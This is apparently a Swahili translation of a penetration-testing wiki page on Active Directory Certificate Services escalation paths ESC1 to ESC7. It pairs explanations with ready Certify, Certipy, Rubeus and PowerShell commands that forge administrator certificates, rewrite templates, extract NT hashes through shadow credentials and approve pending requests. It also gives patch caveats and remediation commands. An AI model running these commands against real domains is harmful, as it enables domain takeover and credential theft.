# <span class="translation-source-anchor" id="ad-cs-domain-escalation"></span>Kupanda Haki za Kikoa cha AD CS

{{#include ../../../banners/hacktricks-training.md}}


**Huu ni muhtasari wa sehemu za mbinu za kupanda haki katika machapisho:**

- [https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf)<sup>[[6]](#references)</sup>
- [https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7](https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7)<sup>[[7]](#references)</sup>
- [https://github.com/ly4k/Certipy](https://github.com/ly4k/Certipy)

## <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc1"></span>Violezo vya Cheti Vilivyosanidiwa Vibaya - ESC1

### <span class="translation-source-anchor" id="explanation"></span>Maelezo

### <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc1-explained"></span>Maelezo ya Violezo vya Cheti Vilivyosanidiwa Vibaya - ESC1

- **CA ya Biashara huwapa watumiaji wenye haki chache ruhusa za kujiandikisha.**
- **Idhini ya msimamizi haihitajiki.**
- **Sahihi kutoka kwa wafanyakazi walioidhinishwa hazihitajiki.**
- **Vifafanuzi vya usalama kwenye violezo vya cheti vina ruhusa pana kupita kiasi, hivyo kuwawezesha watumiaji wenye haki chache kupata ruhusa za kujiandikisha.**
- **Violezo vya cheti vimesanidiwa ili kubainisha EKU zinazorahisisha uthibitishaji:**
  - Vitambulishi vya Matumizi ya Ufunguo Zilizopanuliwa (EKU), kama vile Uthibitishaji wa Mteja (OID 1.3.6.1.5.5.7.3.2), Uthibitishaji wa Mteja wa PKINIT (1.3.6.1.5.2.3.4), Kuingia kwa Kadi Mahiri (OID 1.3.6.1.4.1.311.20.2.2), Matumizi Yoyote (OID 2.5.29.37.0), au kutokuwa na EKU (SubCA), vimejumuishwa.
- **Kiolezo kinaruhusu waombaji kujumuisha subjectAltName katika Ombi la Kusaini Cheti (CSR):**
  - Active Directory (AD) hutanguliza subjectAltName (SAN) katika cheti kwa ajili ya kuthibitisha utambulisho, ikiwa ipo. Hii ina maana kwamba kwa kubainisha SAN katika CSR, cheti kinaweza kuombwa ili kuiga mtumiaji yeyote (kwa mfano, msimamizi wa kikoa). Iwapo mwombaji anaweza kubainisha SAN huonyeshwa katika kitu cha AD cha kiolezo cha cheti kupitia sifa ya `mspki-certificate-name-flag`. Sifa hii ni kinyago cha biti, na kuwepo kwa alama ya `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` huruhusu mwombaji kubainisha SAN.

> [!CAUTION]
> Mipangilio hii hubainisha kiolezo kinachoweza kuwa ESC1, si njia kamili ya kujifanya mtu mwingine. Thibitisha kuwa mkuu lengwa anaweza kujiandikisha kwenye CA inayochapisha kiolezo, kwamba uandikishaji kwenye CA unaruhusiwa, na kwamba cheti kilichotolewa kinakidhi kanuni kali za ulinganishaji wa SID za sehemu ya mwisho ya uthibitishaji. KDC za sasa zilizopatiwa viraka zinaweza kukataa UPN iliyoombwa ikiwa SID ya cheti hailingani na lengwa; tazama [mwongozo wa Microsoft kuhusu ulinganishaji wa vyeti](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

Ruhusa za kujiandikisha zilizopewa **Kompyuta za Kikoa** zinaweza kufanya utambulisho wa kompyuta uliowekwa tayari ustahiki, hata kama mtumiaji wa awali hawezi kujiandikisha. Tathmini ruhusa za mkuu wa kompyuta kando. Angalia `msPKI-Minimal-Key-Size` kabla ya kutuma ombi: kiolezo kinachohitaji funguo za RSA za biti 4096 kitakataa chaguo-msingi la biti 2048 la mteja. SID lengwa iliyotolewa kwenye ombi inaweza kutatua kutolingana kwa SID tu ikiwa CA na KDC zitakubali cheti na ulinganishaji utakaotokana nacho; bendera za kiolezo wala ACE ya Enroll pekee hazithibitishi hilo.

Kipengele hiki wakati mwingine huwashwa ili kusaidia uundaji wa vyeti vya HTTPS au vya seva pangishi papo hapo na bidhaa au huduma za usambazaji, au kwa sababu ya kutoelewa.

Imebainishwa kuwa kuunda cheti kwa chaguo hili husababisha onyo, jambo ambalo halitokei wakati kiolezo cha cheti kilichopo (kama vile kiolezo cha `WebServer`, ambacho `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` imewashwa) kinanakiliwa na kisha kurekebishwa ili kujumuisha OID ya uthibitishaji.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="abuse"></span>Matumizi Mabaya

Ili **kupata violezo vya vyeti vilivyo hatarini** unaweza kuendesha:

```bash
Certify.exe find /vulnerable
certipy find -username john@corp.local -password Passw0rd -dc-ip 172.16.126.128
```

Ili **kutumia vibaya udhaifu huu na kujifanya msimamizi** mtu anaweza kuendesha:

```bash
# Impersonate by setting SAN to a target principal (UPN or sAMAccountName)
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator@corp.local

# Optionally pin the target's SID into the request (post-2022 SID mapping aware)
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator /sid:S-1-5-21-1111111111-2222222222-3333333333-500

# Some CAs accept an otherName/URL SAN attribute carrying the SID value as well
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator \
  /url:tag:microsoft.com,2022-09-14:sid:S-1-5-21-1111111111-2222222222-3333333333-500

# Certipy equivalent
certipy req -username john@corp.local -password Passw0rd! -target-ip ca.corp.local -ca 'corp-CA' \
  -template 'ESC1' -upn 'administrator@corp.local'
```

Kisha unaweza kubadilisha **cheti kilichozalishwa kuwa umbizo la `.pfx`** na kukitumia **kuthibitisha utambulisho kwa kutumia Rubeus au certipy** tena:<sup>[[5]](#references)</sup>

```bash
Rubeus.exe asktgt /user:localdomain /certificate:localadmin.pfx /password:password123! /ptt
certipy auth -pfx 'administrator.pfx' -username 'administrator' -domain 'corp.local' -dc-ip 172.16.19.100
```

Programu za Windows za mfumo wa jozi "Certreq.exe" na "Certutil.exe" zinaweza kutumika kutengeneza PFX: https://gist.github.com/b4cktr4ck2/95a9b908e57460d9958e8238f85ef8ee

Uorodheshaji wa violezo vya vyeti katika schema ya usanidi ya Forest ya AD, hasa vile visivyohitaji idhini au sahihi, vilivyo na EKU ya Uthibitishaji wa Mteja au Kuingia kwa Kadi Mahiri, na vilivyo na bendera ya `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` iliyowashwa, unaweza kufanywa kwa kutumia hoja ifuatayo ya LDAP:

```
(&(objectclass=pkicertificatetemplate)(!(mspki-enrollmentflag:1.2.840.113556.1.4.804:=2))(|(mspki-ra-signature=0)(!(mspki-rasignature=*)))(|(pkiextendedkeyusage=1.3.6.1.4.1.311.20.2.2)(pkiextendedkeyusage=1.3.6.1.5.5.7.3.2)(pkiextendedkeyusage=1.3.6.1.5.2.3.4)(pkiextendedkeyusage=2.5.29.37.0)(!(pkiextendedkeyusage=*)))(mspkicertificate-name-flag:1.2.840.113556.1.4.804:=1))
```

## <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc2"></span>Violezo vya Vyeti Vilivyosanidiwa Vibaya - ESC2

### <span class="translation-source-anchor" id="explanation-1"></span>Maelezo

Hali ya pili ya matumizi mabaya ni tofauti ya hali ya kwanza:

1. Haki za kujiandikisha hupewa watumiaji wasio na mapendeleo mengi na CA ya Enterprise.
2. Sharti la idhini ya msimamizi limezimwa.
3. Sharti la sahihi zilizoidhinishwa limeondolewa.
4. Kifafanuzi cha usalama chenye ruhusa nyingi kupita kiasi kwenye kiolezo cha cheti huwapa watumiaji wasio na mapendeleo mengi haki za kujiandikisha kwa cheti.
5. **Kiolezo cha cheti kimefafanuliwa kujumuisha EKU ya Any Purpose au kutokuwa na EKU.**

**EKU ya Any Purpose** humwezesha mshambulizi kupata cheti kwa **madhumuni yoyote**, yakiwemo uthibitishaji wa mteja, uthibitishaji wa seva, kusaini msimbo, n.k. **Mbinu iliyotumiwa kwa ESC3** inaweza kutumika kutumia vibaya hali hii.

Vyeti **visivyo na EKU**, vinavyofanya kazi kama vyeti vya CA tanzu, vinaweza kutumiwa vibaya kwa **madhumuni yoyote** na **pia vinaweza kutumiwa kusaini vyeti vipya**. Kwa hivyo, mshambulizi anaweza kubainisha EKU au sehemu zozote anazotaka katika vyeti vipya kwa kutumia cheti cha CA tanzu.

Hata hivyo, vyeti vipya vilivyoundwa kwa ajili ya **uthibitishaji wa kikoa** havitafanya kazi ikiwa CA tanzu haiaminiki na kipengee cha **`NTAuthCertificates`** , ambalo ndilo chaguo-msingi. Hata hivyo, mshambulizi bado anaweza kuunda **vyeti vipya vyenye EKU yoyote** na thamani zozote za cheti. Hivi vinaweza **kutumiwa vibaya** kwa madhumuni mbalimbali (k.m., kusaini msimbo, uthibitishaji wa seva, n.k.) na vinaweza kuwa na athari kubwa kwa programu nyingine kwenye mtandao kama vile SAML, AD FS, au IPSec.<sup>[[6]](#references)</sup>

Ili kuorodhesha violezo vinavyolingana na hali hii katika schema ya usanidi ya Forest ya AD, hoja ifuatayo ya LDAP inaweza kuendeshwa:

```
(&(objectclass=pkicertificatetemplate)(!(mspki-enrollmentflag:1.2.840.113556.1.4.804:=2))(|(mspki-ra-signature=0)(!(mspki-rasignature=*)))(|(pkiextendedkeyusage=2.5.29.37.0)(!(pkiextendedkeyusage=*))))
```

## <span class="translation-source-anchor" id="misconfigured-enrolment-agent-templates---esc3"></span>Violezo vya Wakala wa Usajili Vilivyosanidiwa Vibaya - ESC3

### <span class="translation-source-anchor" id="explanation-2"></span>Maelezo

Hali hii inafanana na ya kwanza na ya pili, lakini **ikitumia vibaya** **EKU tofauti** (Certificate Request Agent) na **violezo 2 tofauti** (kwa hivyo ina seti 2 za mahitaji),

**EKU ya Certificate Request Agent** (OID 1.3.6.1.4.1.311.20.2.1), inayojulikana kama **Enrollment Agent** katika nyaraka za Microsoft, humwezesha mkuu wa usalama **kujiandikisha** kupata **cheti** **kwa niaba ya mtumiaji mwingine**.

**“Wakala wa uandikishaji”** hujiandikisha katika **kiolezo** hicho na kutumia **cheti kinachotokana nacho kutia sahihi ya pamoja kwenye CSR kwa niaba ya mtumiaji mwingine**. Kisha **hutuma** **CSR iliyotiwa sahihi ya pamoja** kwa CA, na kujiandikisha katika **kiolezo** kinachoruhusu **“kujiandikisha kwa niaba ya”**, na CA hujibu kwa **cheti cha mtumiaji “mwingine”**.<sup>[[6]](#references)</sup>

**Mahitaji 1:**

- CA ya Enterprise huwapa watumiaji wenye mapendeleo ya chini haki za kujiandikisha.
- Sharti la idhini ya msimamizi halijajumuishwa.
- Hakuna sharti la saini zilizoidhinishwa.
- Kielezi cha usalama cha kiolezo cha cheti kinaruhusu ruhusa nyingi kupita kiasi, kikitoa haki za kujiandikisha kwa watumiaji wenye mapendeleo ya chini.
- Kiolezo cha cheti kinajumuisha EKU ya Certificate Request Agent, inayowezesha kuomba vyeti vya violezo vingine kwa niaba ya wakuu wengine wa usalama.

**Mahitaji 2:**

- CA ya Enterprise huwapa watumiaji wenye mapendeleo ya chini haki za kujiandikisha.
- Idhini ya msimamizi inakwepwa.
- Kiolezo lengwa cha toleo la 1 kinaweza kukubali wakala wa uandikishaji bila vidhibiti vipya zaidi vya sera ya utoaji vilivyo na vigezo maalum; kwa toleo la 2 au jipya zaidi, tathmini mahitaji yake ya utoaji yanayohusu sera ya programu na saini zilizoidhinishwa, badala ya kukiondoa kiolezo kwa msingi wa toleo pekee.
- EKU iliyobainishwa katika kiolezo cha cheti huruhusu uthibitishaji wa kikoa.
- Vizuizi vya mawakala wa uandikishaji havitumiki kwenye CA.

Kiolezo lengwa lazima pia kichapishwe na CA iliyochaguliwa, kiruhusu akaunti lengwa kujiandikisha, na kiunge mkono matumizi yaliyokusudiwa ya uthibitishaji wa kikoa. Angalia sifa zinazohitajika za subject/SAN kwenye akaunti hiyo; kwa mfano, kiolezo kinachounda subject ya barua pepe kutoka AD hakiwezi kutoa cheti kwa akaunti isiyo na thamani inayohitajika ya `mail`. Cheti cha wakala pekee hakitimizi masharti haya ya kiolezo lengwa.

### <span class="translation-source-anchor" id="abuse-1"></span>Matumizi Mabaya

Unaweza kutumia [**Certify**](https://github.com/GhostPack/Certify) au [**Certipy**](https://github.com/ly4k/Certipy) kutumia vibaya hali hii:<sup>[[4]](#references)</sup>

```bash
# Request an enrollment agent certificate
Certify.exe request /ca:DC01.DOMAIN.LOCAL\DOMAIN-CA /template:Vuln-EnrollmentAgent
certipy req -username john@corp.local -password Passw0rd! -target-ip ca.corp.local' -ca 'corp-CA' -template 'templateName'

# Enrollment agent certificate to issue a certificate request on behalf of
# another user to a template that allow for domain authentication
Certify.exe request /ca:DC01.DOMAIN.LOCAL\DOMAIN-CA /template:User /onbehalfof:CORP\itadmin /enrollment:enrollmentcert.pfx /enrollcertpwd:asdf
certipy req -username john@corp.local -password Pass0rd! -target-ip ca.corp.local -ca 'corp-CA' -template 'User' -on-behalf-of 'corp\administrator' -pfx 'john.pfx'

# Use Rubeus with the certificate to authenticate as the other user
Rubeu.exe asktgt /user:CORP\itadmin /certificate:itadminenrollment.pfx /password:asdf
```

CA za Enterprise zinaweza kuweka vikwazo kwa **watumiaji** wanaoruhusiwa **kupata** **cheti cha wakala wa uandikishaji**, violezo ambavyo **mawakala** wanaruhusiwa kujiandikisha ndani yake, na **akaunti** ambazo wakala wa uandikishaji anaweza kuzitendea kwa niaba yake. Hili hufanywa kwa kufungua `certsrc.msc` **snap-in**, **kubofya CA kwa kitufe cha kulia**, **kubofya Properties**, kisha **kwenda** kwenye kichupo cha “Enrollment Agents”.

Hata hivyo, imebainika kuwa mpangilio wa **chaguomsingi** wa CAs ni “**Usizuie mawakala wa uandikishaji**.” Wasimamizi wanapowasha kizuizi kwa mawakala wa uandikishaji kwa kuweka “Zuia mawakala wa uandikishaji,” usanidi chaguomsingi hubaki kuwa na ruhusa pana mno. Huruhusu **kila mtu** kujiandikisha katika violezo vyote kama mtu yeyote.

### <span class="translation-source-anchor" id="windows-only-powershell-pocs-with-certi-bhai"></span>PoC za PowerShell za Windows pekee kwa kutumia Certi-Bhai

[**Certi-Bhai**](https://github.com/incredibleindishell/Certi-Bhai) hutekeleza ESC1 na ESC2/ESC3 bila kutumia Certify au Certipy. Skripti zake huunda ufunguo wa RSA wa biti 2048 unaoweza kuhamishwa kwa kutumia API ya COM ya `X509Enrollment`, huunda ombi la PKCS#10, hugundua `pKIEnrollmentService` ya kwanza kupitia LDAP, hulituma kupitia `CertificateAuthority.Request`, husakinisha jibu katika `Cert:\CurrentUser\My`, na kuhamisha PFX iliyosimbwa kwa Base64. Skripti ya ESC1 huongeza SAN ya UPN iliyochaguliwa na mshambuliaji (`XCN_CERT_ALT_NAME_USER_PRINCIPLE_NAME`, thamani `0xb`), ilhali skripti za ESC2/ESC3 hutumia cheti cha kwanza kusaini ombi la PKCS#7 la kutenda kwa niaba ya mtu mwingine.<sup>[[27]](#references)</sup>

```powershell
# ESC1: supply the identity in the subject and UPN SAN
.\ESC1\esc1.ps1 -subjectName "CN=Administrator,CN=Users,DC=corp,DC=local" `
  -altName "administrator@corp.local" -templateName "VulnESC1" -pfxPass "PfxPass!"

# ESC2/ESC3: obtain an agent-capable certificate, then enroll for the target
.\ESC3\esc3_working.ps1 -templateName "VulnEnrollmentAgent" `
  -target_user "administrator" -domain "CORP" -pfxPass "PfxPass!"
```

Skripti huchapisha Base64 ya **PFX**, ambayo inajumuisha ufunguo wa faragha, kwa matumizi ya moja kwa moja na Rubeus. Usibadilishe na `[Convert]::ToBase64String($cert.RawData)`: `RawData` husimba cheti cha umma pekee na hakiwezi kusaini ombi la PKINIT.<sup>[[5]](#references)[[27]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:administrator /certificate:<BASE64_PFX> /password:PfxPass! /nowrap
```

## <span class="translation-source-anchor" id="vulnerable-certificate-template-access-control---esc4"></span>Udhibiti wa Ufikiaji wa Kiolezo cha Cheti Kilicho Hatarini - ESC4

### <span class="translation-source-anchor" id="explanation-3"></span>**Maelezo**

**Kifafanuzi cha usalama** kwenye **violezo vya vyeti** hufafanua **ruhusa** ambazo **wakuu wa AD** mahususi wanazo kuhusiana na kiolezo.

Iwapo **mshambuliaji** ana **ruhusa** zinazohitajika za **kubadilisha** **kiolezo** na **kuanzisha** **mipangilio yoyote isiyo sahihi inayoweza kutumiwa vibaya** iliyoelezwa katika **sehemu zilizotangulia**, inaweza kuwezesha upandishaji wa marupurupu.

Ruhusa muhimu zinazotumika kwa violezo vya vyeti ni pamoja na:<sup>[[6]](#references)</sup>

- **Mmiliki:** Hutoa udhibiti wa moja kwa moja juu ya kifaa, na kuruhusu kubadilishwa kwa sifa zake zozote.
- **FullControl:** Hutoa mamlaka kamili juu ya kifaa, ikijumuisha uwezo wa kubadilisha sifa zozote.
- **WriteOwner:** Huruhusu kubadilisha mmiliki wa kifaa na kumweka mkuu anayedhibitiwa na mshambuliaji.
- **WriteDacl:** Huruhusu kurekebisha vidhibiti vya ufikiaji, na huenda ikampa mshambuliaji FullControl.
- **WriteProperty:** Hutoa idhini ya kuhariri sifa zozote za kifaa.

Pia kagua DACL kwenye kontena la `CN=Certificate Templates,CN=Public Key Services,CN=Services,...`. ACE ya `CreateChild` inayohusika na inayohusu darasa la [`pKICertificateTemplate`](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adsc/db4b45f7-e57a-4ae1-9b8f-1b107b69d98c), au udhibiti kamili wa jumla, inaweza kutumiwa kuunda kifaa kipya cha kiolezo. [Nyaraka za Microsoft](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-wcce/9279abb2-3dfa-4631-845c-43c187ac4b44) zinaeleza kuwa kontena huhifadhi vifaa hivi vya violezo. Kagua ACE za deny zinazolingana na urithi kabla ya kuamua iwapo uundaji utafanikiwa. Kiolezo kilichoundwa hakiatoi cheti chenyewe: CA lazima ikichapishe, principal anayeomba anahitaji ruhusa ya kujiandikisha, na cheti lazima kiunganishwe na utambulisho uliokusudiwa kwenye sehemu ya mwisho ya uthibitishaji.

### <span class="translation-source-anchor" id="abuse-2"></span>Matumizi Mabaya

Ili kutambua principal walio na haki za kuhariri violezo na vitu vingine vya PKI, hesabu kwa kutumia Certify:

```bash
Certify.exe find /showAllPermissions
Certify.exe pkiobjects /domain:corp.local /showAdmins
```

Mfano wa kupandisha haki kama ule uliotangulia:

<figure><img src="../../../images/image (814).png" alt=""><figcaption></figcaption></figure>

ESC4 hutokea mtumiaji anapokuwa na haki za kuandika kwenye kiolezo cha cheti. Kwa mfano, hali hii inaweza kutumiwa vibaya ili kubatilisha usanidi wa kiolezo cha cheti na kukifanya kiwe hatarini kwa ESC1.

Kiolezo ambacho tayari humruhusu mwombaji kuweka mada lakini kina matumizi ya Uthibitishaji wa Seva pekee si, chenyewe, kiolezo cha kuingia kwa mtumiaji. Akiwa na haki halisi za kudhibiti kiolezo, mshambulizi anaweza kubadilisha EKU zake za uthibitishaji au sera za programu kabla ya kuomba cheti; [Microsoft inaeleza madhumuni ya EKU ya Kuingia kwa Smartcard](https://learn.microsoft.com/en-us/windows-server/identity/ad-cs/certificate-template-concepts). Thibitisha kuwa CA inachapisha kiolezo kilichorekebishwa, mwombaji anaweza kujiandikisha, masharti ya idhini/sahihi yametimizwa, na cheti kilichotolewa kimeunganishwa na akaunti iliyokusudiwa. Hasa, [vidhibiti vya kikoa vilivyopachikwa viraka katika hali ya Utekelezaji Kamili](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers) hukataa vyeti visivyo na ulinganishaji thabiti; kuongeza UPN ya mlengwa kwenye ombi hakupiti sharti hilo.

Kama tunavyoweza kuona katika njia iliyo hapo juu, ni `JOHNPC` pekee iliyo na haki hizi, lakini mtumiaji wetu `JOHN` ana kiungo kipya cha `AddKeyCredentialLink` kwenda kwa `JOHNPC`. Kwa kuwa mbinu hii inahusiana na vyeti, nimetekeleza shambulizi hili pia, linalojulikana kama [Vitambulisho Vivuli](https://posts.specterops.io/shadow-credentials-abusing-key-trust-account-mapping-for-takeover-8ee1a53566ab).<sup>[[8]](#references)</sup> Huu hapa muhtasari mfupi wa amri ya `shadow auto` ya Certipy ya kupata heshi ya NT ya mwathiriwa.

```bash
certipy shadow auto 'corp.local/john:Passw0rd!@dc.corp.local' -account 'johnpc'
```

**Certipy** inaweza kubatilisha usanidi wa kiolezo cha cheti kwa amri moja. Kwa **chaguo-msingi**, Certipy **itabatilisha** usanidi ili kukifanya **kiwe hatarini kwa ESC1**. Tunaweza pia kubainisha kigezo cha **`-save-old` ili kuhifadhi usanidi wa awali**, jambo litakalofaa kwa **kurejesha** usanidi baada ya shambulizi letu.

```bash
# Make template vuln to ESC1
certipy template -username john@corp.local -password Passw0rd -template ESC4-Test -save-old

# Exploit ESC1
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template ESC4-Test -upn administrator@corp.local

# Restore config
certipy template -username john@corp.local -password Passw0rd -template ESC4-Test -configuration ESC4-Test.json
```

## <span class="translation-source-anchor" id="vulnerable-pki-object-access-control---esc5"></span>Udhibiti wa Ufikiaji wa Vitu vya PKI Vilivyo Hatarini - ESC5

### <span class="translation-source-anchor" id="explanation-4"></span>Maelezo

Mtandao mpana wa mahusiano yaliyounganishwa yanayotegemea ACL, unaojumuisha vitu kadhaa zaidi ya violezo vya cheti na mamlaka ya cheti, unaweza kuathiri usalama wa mfumo mzima wa AD CS. Vitu hivi, ambavyo vinaweza kuathiri usalama kwa kiasi kikubwa, vinajumuisha:

- Kitu cha kompyuta cha AD cha seva ya CA, ambacho kinaweza kuathiriwa kupitia mbinu kama S4U2Self au S4U2Proxy.
- Seva ya RPC/DCOM ya seva ya CA.
- Kitu au kontena lolote la AD lililo chini ya njia mahususi ya kontena `CN=Public Key Services,CN=Services,CN=Configuration,DC=<DOMAIN>,DC=<COM>`. Njia hii inajumuisha, lakini haiishii kwa, kontena na vitu kama vile kontena la Violezo vya Vyeti, kontena la Mamlaka za Uthibitishaji, kitu cha NTAuthCertificates, na Kontena la Huduma za Uandikishaji.

Usalama wa mfumo wa PKI unaweza kuathiriwa ikiwa mshambulizi mwenye haki chache ataweza kudhibiti mojawapo ya vipengele hivi muhimu.<sup>[[6]](#references)</sup>

## EDITF_ATTRIBUTESUBJECTALTNAME2 - ESC6

### <span class="translation-source-anchor" id="explanation-5"></span>Maelezo

Mada iliyojadiliwa katika [**chapisho la CQure Academy**](https://cqureacademy.com/blog/enhanced-key-usage) pia inagusia athari za alama ya **`EDITF_ATTRIBUTESUBJECTALTNAME2`** , kama zilivyoelezwa na Microsoft. Mipangilio hii, inapowashwa kwenye Mamlaka ya Uidhinishaji (CA), huruhusu kujumuishwa kwa **thamani zilizobainishwa na mtumiaji** katika **jina mbadala la mhusika** kwa **ombi lolote**, yakiwemo maombi yaliyoundwa kutoka Active Directory®. Kwa hiyo, kipengele hiki humruhusu **mwingiliaji** kujiandikisha kupitia **kiolezo chochote** kilichosanidiwa kwa **uthibitishaji** wa kikoa—hasa vile vinavyoruhusu watumiaji **wasio na haki maalum** kujiandikisha, kama kiolezo cha kawaida cha User. Kwa hivyo, cheti kinaweza kupatikana, na kumwezesha mwingiliaji kujithibitisha kama msimamizi wa kikoa au **huluki nyingine yoyote inayotumika** ndani ya kikoa.<sup>[[9]](#references)</sup>

**Dokezo**: Mbinu ya kuongeza **majina mbadala** kwenye Ombi la Kusaini Cheti (CSR), kupitia hoja ya `-attrib "SAN:"` katika `certreq.exe` (inayorejelewa kama “Name Value Pairs”), **inatofautiana** na mkakati wa kutumia vibaya SAN katika ESC1. Hapa, tofauti ipo katika **jinsi maelezo ya akaunti yanavyofungashwa**—ndani ya sifa ya cheti badala ya kiendelezi.

### <span class="translation-source-anchor" id="abuse-3"></span>Matumizi Mabaya

Ili kuthibitisha kama mpangilio umewashwa, mashirika yanaweza kutumia amri ifuatayo pamoja na `certutil.exe`:

```bash
certutil -config "CA_HOST\CA_NAME" -getreg "policy\EditFlags"
```

Operesheni hii kimsingi hutumia **ufikiaji wa sajili ya mbali**; kwa hivyo, mbinu mbadala inaweza kuwa:

```bash
reg.exe query \\<CA_SERVER>\HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration\<CA_NAME>\PolicyModules\CertificateAuthority_MicrosoftDefault.Policy\ /v EditFlags
```

Zana kama [**Certify**](https://github.com/GhostPack/Certify) na [**Certipy**](https://github.com/ly4k/Certipy) zinaweza kutambua usanidi huu usio sahihi na kuutumia vibaya:<sup>[[4]](#references)</sup>

```bash
# Detect vulnerabilities, including this one
Certify.exe find

# Exploit vulnerability
Certify.exe request /ca:dc.domain.local\theshire-DC-CA /template:User /altname:localadmin
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template User -upn administrator@corp.local
```

Ili kubadilisha mipangilio hii, ikiwa una haki za **msimamizi wa kikoa** au zilizo sawa, unaweza kutekeleza amri ifuatayo kutoka kituo chochote cha kazi:

```bash
certutil -config "CA_HOST\CA_NAME" -setreg policy\EditFlags +EDITF_ATTRIBUTESUBJECTALTNAME2
```

Ili kuzima usanidi huu katika mazingira yako, alama hiyo inaweza kuondolewa kwa:

```bash
certutil -config "CA_HOST\CA_NAME" -setreg policy\EditFlags -EDITF_ATTRIBUTESUBJECTALTNAME2
```

> [!WARNING]
> Baada ya masasisho ya usalama ya Mei 2022, **vyeti** vipya vitakavyotolewa vitakuwa na **kiendelezi cha usalama** kinachojumuisha sifa ya **`objectSid` ya mwombaji**. Kwa ESC1, SID hii hutokana na SAN iliyobainishwa. Hata hivyo, kwa **ESC6**, SID huakisi **`objectSid` ya mwombaji**, si SAN.\
> Ili kutumia ESC6 vibaya, ni muhimu mfumo uwe katika hatari ya ESC10 (Ulinganifu Dhaifu wa Vyeti), ambayo huipa kipaumbele **SAN badala ya kiendelezi kipya cha usalama**.

## <span class="translation-source-anchor" id="vulnerable-certificate-authority-access-control---esc7"></span>Udhibiti wa Ufikiaji wa Mamlaka ya Uidhinishaji wa Vyeti Ulio Hatarini - ESC7

### <span class="translation-source-anchor" id="attack-1"></span>Shambulio la 1

#### <span class="translation-source-anchor" id="explanation-6"></span>Maelezo

Udhibiti wa ufikiaji wa mamlaka ya uidhinishaji wa vyeti hudumishwa kupitia seti ya ruhusa zinazosimamia vitendo vya CA. Ruhusa hizi zinaweza kuangaliwa kwa kufungua `certsrv.msc`, kubofya CA kwa kitufe cha kulia cha kipanya, kuchagua sifa, kisha kwenda kwenye kichupo cha Usalama. Zaidi ya hayo, ruhusa zinaweza kuorodheshwa kwa kutumia moduli ya PSPKI na amri kama vile:

```bash
Get-CertificationAuthority -ComputerName dc.domain.local | Get-CertificationAuthorityAcl | select -expand Access
```

Hii hutoa maarifa kuhusu haki kuu, yaani **`ManageCA`** na **`ManageCertificates`**, zinazohusiana na majukumu ya “msimamizi wa CA” na “Msimamizi wa Vyeti” mtawalia.<sup>[[6]](#references)</sup>

#### <span class="translation-source-anchor" id="abuse-4"></span>Matumizi Mabaya

Kuwa na haki za **`ManageCA`** kwenye mamlaka ya cheti humwezesha mtumiaji mkuu kurekebisha mipangilio kwa mbali kwa kutumia PSPKI. Hii inajumuisha kuwasha au kuzima alama ya **`EDITF_ATTRIBUTESUBJECTALTNAME2`** ili kuruhusu kubainisha SAN katika kiolezo chochote, jambo muhimu katika kupandisha mamlaka ya kikoa.

Mchakato huu unaweza kurahisishwa kwa kutumia cmdlet ya **Enable-PolicyModuleFlag** ya PSPKI, inayowezesha kufanya marekebisho bila kutumia kiolesura cha GUI moja kwa moja.

Kuwa na haki za **`ManageCertificates`** hurahisisha kuidhinisha maombi yanayosubiri, na hivyo kukwepa kwa ufanisi kinga ya "idhini ya msimamizi wa cheti cha CA".

Mchanganyiko wa moduli za **Certify** na **PSPKI** unaweza kutumiwa kuomba, kuidhinisha na kupakua cheti:

```bash
# Request a certificate that will require an approval
Certify.exe request /ca:dc.domain.local\theshire-DC-CA /template:ApprovalNeeded
[...]
[*] CA Response      : The certificate is still pending.
[*] Request ID       : 336
[...]

# Use PSPKI module to approve the request
Import-Module PSPKI
Get-CertificationAuthority -ComputerName dc.domain.local | Get-PendingRequest -RequestID 336 | Approve-CertificateRequest

# Download the certificate
Certify.exe download /ca:dc.domain.local\theshire-DC-CA /id:336
```

### <span class="translation-source-anchor" id="attack-2"></span>Shambulio la 2

#### <span class="translation-source-anchor" id="explanation-7"></span>Maelezo

> [!WARNING]
> Katika **shambulio lililotangulia** , ruhusa za **`Manage CA`** zilitumiwa **kuwasha** alama ya **EDITF_ATTRIBUTESUBJECTALTNAME2** ili kutekeleza **shambulio la ESC6**, lakini hili halitakuwa na athari yoyote hadi huduma ya CA (`CertSvc`) iwashwe upya. Mtumiaji aliye na haki ya ufikiaji ya `Manage CA` pia anaruhusiwa **kuanzisha upya huduma**. Hata hivyo, **hii haimaanishi kwamba mtumiaji anaweza kuanzisha upya huduma akiwa mbali**. Zaidi ya hayo, **ESC6 huenda isifanye kazi moja kwa moja** katika mazingira mengi yaliyowekewa viraka kutokana na masasisho ya usalama ya Mei 2022.

Kwa hiyo, shambulio jingine limewasilishwa hapa.

Perquisites:

- Ruhusa ya **`ManageCA`** pekee
- Ruhusa ya **`Manage Certificates`** (inaweza kutolewa kutoka kwa **`ManageCA`**)
- Kiolezo cha cheti cha **`SubCA`** lazima **kiwezeshwe** (kinaweza kuwezeshwa kutoka kwa **`ManageCA`**)

